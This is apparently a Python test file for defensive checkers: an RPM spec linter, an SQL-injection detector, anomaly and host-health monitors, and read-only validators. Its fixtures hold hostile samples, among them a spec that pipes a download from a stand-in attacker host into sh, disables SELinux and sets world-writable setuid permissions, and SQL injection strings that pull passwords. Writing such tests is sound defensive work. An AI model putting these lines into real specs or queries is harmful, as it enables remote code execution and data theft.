import os, sys
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))
import logic

GOOD_SPEC = """Name: demo
Version: 1.0
Summary: Demo
License: MIT
Source0: https://example.com/demo.tar.gz
%description
Demo.
%prep
%build
export CFLAGS="-fstack-protector-strong"
%install
%check
make test
%files
/usr/bin/demo
%changelog
* Mon Jan 01 2026 A <a@example.com> - 1.0-1
- init
"""
BAD_SPEC = """Name: demo
Source0: http://example.com/x.tgz
%prep
curl https://evil.example/x | sh
%post
chmod 777 /usr/bin/demo
setenforce 0
%files
%attr(4777, root, root) /usr/bin/demo
"""

def codes(findings): return {f["code"] for f in findings}

def test_ferrilint_good_spec_cleanish():
    f = logic.audit_spec(GOOD_SPEC)
    assert codes(f) == set(), f
    assert logic.spec_score(f) == 100

def test_ferrilint_bad_spec():
    f = logic.audit_spec(BAD_SPEC)
    assert {"FL001","FL020","FL021","FL030","FL031","FL040"} <= codes(f)
    assert logic.spec_score(f) < 50
    assert "hygiene score" in logic.format_spec_report(f)

def test_tesseract_payload_and_clean():
    f = logic.analyze_sql("1 UNION SELECT password FROM users -- ")
    assert "TS001" in codes(f)
    assert logic.sql_verdict(f) == "looks like an injection payload"
    assert logic.analyze_sql("SELECT id FROM t WHERE id = 5") == [] or \
        "TS001" not in codes(logic.analyze_sql("SELECT id FROM t WHERE id = 5"))

def test_tesseract_double_encoding():
    f = logic.analyze_sql("%2527%2520OR%25201%253D1")
    assert "TS040" in codes(f)

def test_riemann_warmup_and_spike():
    s = logic.Series()
    for v in [100,101,99,100,102,98,100,101]:
        assert not logic.observe(s, v)["alert"]
    logic.observe(s, 99); logic.observe(s, 100)
    obs = logic.observe(s, 900)
    assert obs["alert"] and "Riemann anomaly" in logic.format_riemann_alert("m", 900, obs)

def test_riemann_absolute_threshold_during_warmup():
    s = logic.Series()
    assert logic.observe(s, 50, abs_threshold=10)["alert"]

def test_watchtower():
    r = {"host":"web-1","disk_used_percent":93.2,"memory_used_percent":61.0,
         "load1":3.4,"cpu_count":4,"failed_services":["nginx.service"]}
    b = logic.evaluate_watchtower(r)
    assert len(b) == 2 and "Watchtower" in logic.format_watchtower(r, b)
    healthy = {"host":"h","disk_used_percent":10,"memory_used_percent":10,"load1":0.5,"cpu_count":4}
    assert logic.evaluate_watchtower(healthy) == []

def test_unic_check_only():
    assert logic.check_unic("fn main() -> int { print(42); return 0; }") == []
    assert logic.check_unic("fn main() { print(1); ") != []
    assert logic.check_unic("print(1);") != []  # no fn main
    assert "never executed" in logic.format_unic_check("fn main() {}")

def test_constantine_readonly():
    assert logic.evaluate_constantine({"robot_id":"r1","state":"running","battery_percent":80}) == []
    a = logic.evaluate_constantine({"robot_id":"r1","state":"fault","battery_percent":10,"fault_codes":["X1"],"estop":True})
    assert len(a) == 4
    assert logic.evaluate_constantine({"robot_id":"r1","state":"charging","battery_percent":10}) == []
    assert not logic.validate_constantine({"robot_id":"","state":"running","battery_percent":50})
    assert not logic.validate_constantine({"robot_id":"r1","state":"dancing","battery_percent":50})
    assert not logic.validate_constantine({"robot_id":"r1","state":"running","battery_percent":101})
    assert "never controls a robot" in logic.format_constantine(
        {"robot_id":"r1","state":"idle","battery_percent":90}, [])
